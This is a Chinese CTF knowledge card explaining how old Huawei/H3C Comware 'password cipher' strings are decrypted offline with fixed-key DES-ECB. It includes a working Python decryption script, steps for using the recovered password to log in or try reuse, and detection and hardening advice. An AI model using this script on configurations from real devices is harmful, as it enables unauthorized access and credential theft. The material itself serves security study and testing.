---
id: ctf-misc-h3c-huawei-des-config-password-decrypt
title: 旧版华为/H3C 配置 cipher 口令离线解密：24 字符密文按 64 字符表还原为字节后，用固定密钥 DES-ECB 解出明文
type: scenario
domain: ctf
path: ctf/misc
technique: h3c-huawei-cipher-fixed-key-des-decrypt
aliases:
- H3C 密码解密
- 华为交换机密码还原
- h3c_DES_crack
- Comware password cipher 解密
- 24 位密文 DES 固定密钥
tags:
- h3c
- huawei
- password-recovery
- des
- config
- decode
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V764
  verified_at: '2026-11-14T15:50:01+08:00'
  notes: 已对照原文与32张截图核对：24 字符密文 aK9Q4I)J'#[Q=^Q`MAF4<1!! 与命令行输出 84432079 一致；复核卡内脚本（64 字符表映射、a→?、4×6bit 大端拼字节、取前 16 字节 DES-ECB 固定密钥 0102030405060708、rstrip \x00），本地运行解出 84432079。Comware $c$3$ 边界描述合理。原文未标注受影响版本故未设置。dedup 与 ctf-misc-h3c-pppoe-cipher-password-pap-capture 为同厂不同技术（related，不合并）。未对真实设备验证。
---

## 一句话结论

旧版华为/H3C（Comware）设备配置中形如「aK9Q4I)J'#[Q=^Q`MAF4<1!!」的 24 字符 cipher 口令是固定密钥 DES 的可逆存储：先把每个字符映射成 64 字符表的序号（`a` 代表 `?`），每 4 个 6-bit 字符拼成 3 字节，共 18 字节，取前 16 字节用密钥 `01 02 03 04 05 06 07 08` 做 DES-ECB 解密，去掉尾部空字节即明文。

## 原理

- 设备验证口令时必须还原明文，所以这类 `password cipher` 对设备是可逆的；旧版实现把 16 字节的 DES 密文用自定义字符表编码成 24 个可打印字符存进配置。
- 编码规则：字符取值 `ord(c) - ord('!')`（即 `!` 到 `` ` `` 共 64 个字符的序号，6-bit）；字母 `a` 是特殊转义，等价于 `?`（因为 `ord('a')-0x21 = 0x40` 超出 6-bit 范围）。4 个字符按大端拼成 24 bit，输出为 3 字节（高、中、低）。
- 24 字符 → 18 字节，前 16 字节是 DES-ECB 密文，密钥是硬编码的 `01..08`，后 2 字节为冗余/填充；解密结果以 `\x00` 结尾，rstrip 后即明文。
- 因为密钥和算法公开且固定，拿到配置密文即可离线还原，不需要设备，也不受型号限制（同算法版本内）。
- 本地已用原案例密文「aK9Q4I)J'#[Q=^Q`MAF4<1!!」验证，解出 `84432079`，与原文一致。
- 边界：Comware 新版本的 `$c$3$...` 是另一套设备可逆算法，本脚本不适用（可参考同设备的回放思路）；不同产品线/版本可能使用不同字符表或密钥，需先用已知明文校验。

## 触发条件

- 拿到旧版华为/H3C 设备配置，其中 `password cipher`/`local-user ... password cipher` 后是 24 字符的可打印串（非 `$c$3$` 形式）。
- 攻击者能离线运行 Python + pycryptodome（Windows 上装 pycryptodome 困难时可在 Linux/Kali 运行）。
- 若配置是 `password simple` 明文则无需解密；`$c$3$` 等新格式需要其他方法。

## 利用步骤

1. 从配置提取 24 字符 cipher 串（注意反引号、引号等特殊字符需原样保留）。
2. 运行下面脚本：字符表映射 → 拼 3 字节 × 6 组 → 取前 16 字节 → DES-ECB 解密 → 去掉 `\x00`。
3. 得到明文口令（原案例为 8 位数字 `84432079`）。
4. 用于登录设备或尝试口令复用；授权测试后轮换并清理明文记录。

## PoC

```python
from Crypto.Cipher import DES

def decode_char(c):
    return ord('?' if c == 'a' else c) - ord('!')

def ascii_to_binary(s):
    assert len(s) == 24
    out = bytearray(18)
    j = 0
    for i in range(0, 24, 4):
        y = 0
        for ch in s[i:i+4]:
            y = (y << 6) | decode_char(ch)
        out[j:j+3] = y.to_bytes(3, 'big')
        j += 3
    return bytes(out)

def decrypt_h3c(p):
    r = ascii_to_binary(p)[:16]
    d = DES.new(b'\x01\x02\x03\x04\x05\x06\x07\x08', DES.MODE_ECB)
    return d.decrypt(r).rstrip(b'\x00')

print(decrypt_h3c("aK9Q4I)J'#[Q=^Q`MAF4<1!!"))  # b'84432079'
```

## 变体与关联

- 关联：[[ctf-misc-h3c-pppoe-cipher-password-pap-capture]]（同厂 `$c$3$` 密文的另一种还原思路：导入设备后走 PAP 抓明文，不需要算法）；[[ctf-misc-cisco-type7-password-xor-decode]]（Cisco type 7 的可逆混淆解码）。
- 变体：同一算法在部分华为路由器/交换机配置中同样可见；密文前 2 字节/字符表变体需先做已知明文验证。
- 边界：新版本 `$c$3$`、强哈希或加密配置不适用；必须拿到 cipher 文本本身。

## 检测与防御

- 检测：配置审计中搜索 `password cipher` 与 24 字符密文；配置泄露后异常登录；离线解密脚本的特征流量不存在，主要靠配置文件访问审计。
- 防御：升级到新版本口令存储（设备可逆但绑定设备/更复杂密钥），避免配置文件外泄；限制配置读取权限与备份加密；集中认证（TACACS+/RADIUS），定期轮换口令。
- 加固：不要把可逆 cipher 当成安全存储；应急账号口令使用高熵随机值。
